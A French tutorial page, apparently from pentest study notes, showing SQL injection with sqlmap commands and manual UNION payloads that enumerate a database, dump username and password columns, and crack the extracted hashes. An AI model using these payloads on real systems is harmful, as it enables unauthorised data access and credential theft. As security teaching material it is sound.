---
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Injection SQL (SQLMap et manuel)

{% hint style="info" %}
Une **injection SQL** est une vulnérabilité de sécurité dans les applications web qui survient lorsque des requêtes SQL malveillantes sont insérées dans des champs d'entrée pour manipuler une base de données sous-jacente. Cela permet à un attaquant d'accéder, de modifier ou de filtrer des données non autorisées. Des outils tels que SQLMap automatisent ce processus en identifiant et exploitant de telles vulnérabilités, effectuant des injections SQL de manière automatisée. Alternativement, les attaquants peuvent également effectuer des attaques d'injection SQL manuellement en manipulant directement les entrées pour obtenir un accès non autorisé à la base de données.
{% endhint %}

## Injection SQL de manière automatisée (SQLMap)

1. Interceptons une demande de recherche avec Burpsuite :

<figure><img src="../../.gitbook/assets/Pasted image 20230819193936.png" alt=""><figcaption></figcaption></figure>

2. Sauvegardons cette demande dans un fichier que nous appellerons **request.req** :

<figure><img src="../../.gitbook/assets/Pasted image 20230819194318.png" alt="" width="563"><figcaption></figcaption></figure>

3. Le fichier contient le **contenu** suivant :

<figure><img src="../../.gitbook/assets/Pasted image 20230819194522.png" alt="" width="563"><figcaption></figcaption></figure>

4. Avec l'outil **SQLMap**, lançons la commande suivante pour voir si ce site web est **vulnérable** à une **attaque SQL** :

```bash
sqlmap -r request.req  -p searchitem --batch  
```

<figure><img src="../../.gitbook/assets/Pasted image 20230819194927.png" alt=""><figcaption></figcaption></figure>

5. Avec cette commande, listons toutes les **bases de données** :

```bash
sqlmap -r request.req  -p searchitem --batch --dbs
```

<figure><img src="../../.gitbook/assets/Pasted image 20230819195305.png" alt="" width="563"><figcaption></figcaption></figure>

6. Avec cette commande, listons toutes les **tables** d'une base de données spécifique :

```bash
sqlmap -r request.req  -p searchitem --batch -D "nom de la base de données" --tables
```

<figure><img src="../../.gitbook/assets/Pasted image 20230819195522.png" alt="" width="563"><figcaption></figcaption></figure>

7. Avec cette commande, listons toutes les **colonnes** d'une table spécifique :

```bash
sqlmap -r request.req  -p searchitem --batch -T "nom de la table" --columns    
```

<figure><img src="../../.gitbook/assets/Pasted image 20230819195705.png" alt=""><figcaption></figcaption></figure>

8. Avec cette commande, visualisons le **contenu** des colonnes :

```bash
sqlmap -r request.req  -p searchitem --batch -T users -C username,password --dump
```

_Si l'outil trouve des mots de passe chiffrés, il les déchiffre automatiquement_ :

<figure><img src="../../.gitbook/assets/Pasted image 20230819200103.png" alt="" width="563"><figcaption></figcaption></figure>

***

## Injection SQL de manière manuelle

1. Interceptons une demande de recherche avec Burpsuite :

<figure><img src="../../.gitbook/assets/Pasted image 20230819193936.png" alt=""><figcaption></figcaption></figure>

2. Envoyons cette demande au **Repeater** :
3. Dans le champ de recherche **searchitem**, ajouter ceci :

```bash
test' order by 100-- -
```

4. Le serveur web nous indique qu'il n'y a **pas autant de colonnes** :

<figure><img src="../../.gitbook/assets/Pasted image 20230819200544.png" alt="" width="563"><figcaption></figcaption></figure>

5. Essayons **jusqu'à ce qu'il n'y ait plus rien** (dans ce cas, il y a 5 colonnes) :

<figure><img src="../../.gitbook/assets/Pasted image 20230819201307.png" alt="" width="563"><figcaption></figcaption></figure>

6. Nous savons maintenant qu'il **y a 5 colonnes**, maintenant avec la fonction **union**, nous allons les **visualiser** :

```arduino
test' union select 1,2,3,4,5-- -
```

<figure><img src="../../.gitbook/assets/Pasted image 20230819201707.png" alt="" width="563"><figcaption></figcaption></figure>

* En cas de **changement du nom** de la 3e colonne, par exemple "test", il **changera également** :

<figure><img src="../../.gitbook/assets/Pasted image 20230819201910.png" alt="" width="563"><figcaption></figcaption></figure>

7. Cela signifie que si nous introduisons la fonction **database()** ou **user()**, le **nom de la base de données** ou le **nom d'utilisateur qui exécute la base de données** sera affiché :

<figure><img src="../../.gitbook/assets/Pasted image 20230819202027.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/Pasted image 20230819202215.png" alt="" width="563"><figcaption></figcaption></figure>

**CI-DESSOUS EST LA PROCÉDURE POUR LISTE MANUELLE :**

1. Listons toutes les **bases de données** :

```bash
test' union select 1,2,schema_name,4,5 from information_schema.schemata-- -
```

<figure><img src="../../.gitbook/assets/Pasted image 20230819202507.png" alt=""><figcaption></figcaption></figure>

2. Listons toutes les **tables** d'une base de données spécifique :

```rust
test' union select 1,2,table_name,4,5 from information_schema.tables where table_schema='nom de la base de données'-- -
```

<figure><img src="../../.gitbook/assets/Pasted image 20230819203224.png" alt=""><figcaption></figcaption></figure>

3. Listons toutes les **colonnes** d'une table spécifique :

```rust
test' union select 1,2,column_name,4,5 from information_schema.columns where table_schema='nom de la base de données' and table_name='nom de la table'-- -
```

<figure><img src="../../.gitbook/assets/Pasted image 20230819203012.png" alt=""><figcaption></figcaption></figure>

4. Visualisons le **contenu des colonnes** username et password (dans ce cas, nous utilisons les colonnes "product name" et "product type") :

```arduino
test' union select 1,username,password,4,5 from users-- -
```

<figure><img src="../../.gitbook/assets/Pasted image 20230819204021.png" alt=""><figcaption></figcaption></figure>

* Listons à nouveau le **contenu des colonnes** username et password :

```scss
test' union select 1,2,group_concat(username,0x3a,password),4,5 from users-- -
```

<figure><img src="../../.gitbook/assets/Pasted image 20230819203730.png" alt=""><figcaption></figcaption></figure>

5. **Copions le contenu** dans la section Pretty de Burpsuite :

<div data-full-width="true"><figure><img src="../../.gitbook/assets/Pasted image 20230819204345.png" alt=""><figcaption></figcaption></figure></div>

6. Ouvrons l'éditeur de texte **Nvim** et collons le texte copié, puis utilisons cette commande pour le formater correctement : `:%s/,/\r/g`
7. Avec cette commande, ne conservons que les hachages et copions-les dans le **ClipBoart** : `cat data | awk '{print $2}' FS=":" | xclip -sel clip`

<figure><img src="../../.gitbook/assets/Pasted image 20230819205327.png" alt="" width="563"><figcaption></figcaption></figure>

8. Enfin, avec le site web [hashes](https://hashes.com/), obtenons les mots de passe en **texte brut** :

<figure><img src="../../.gitbook/assets/Pasted image 20230819205812.png" alt="" width="563"><figcaption></figcaption></figure>
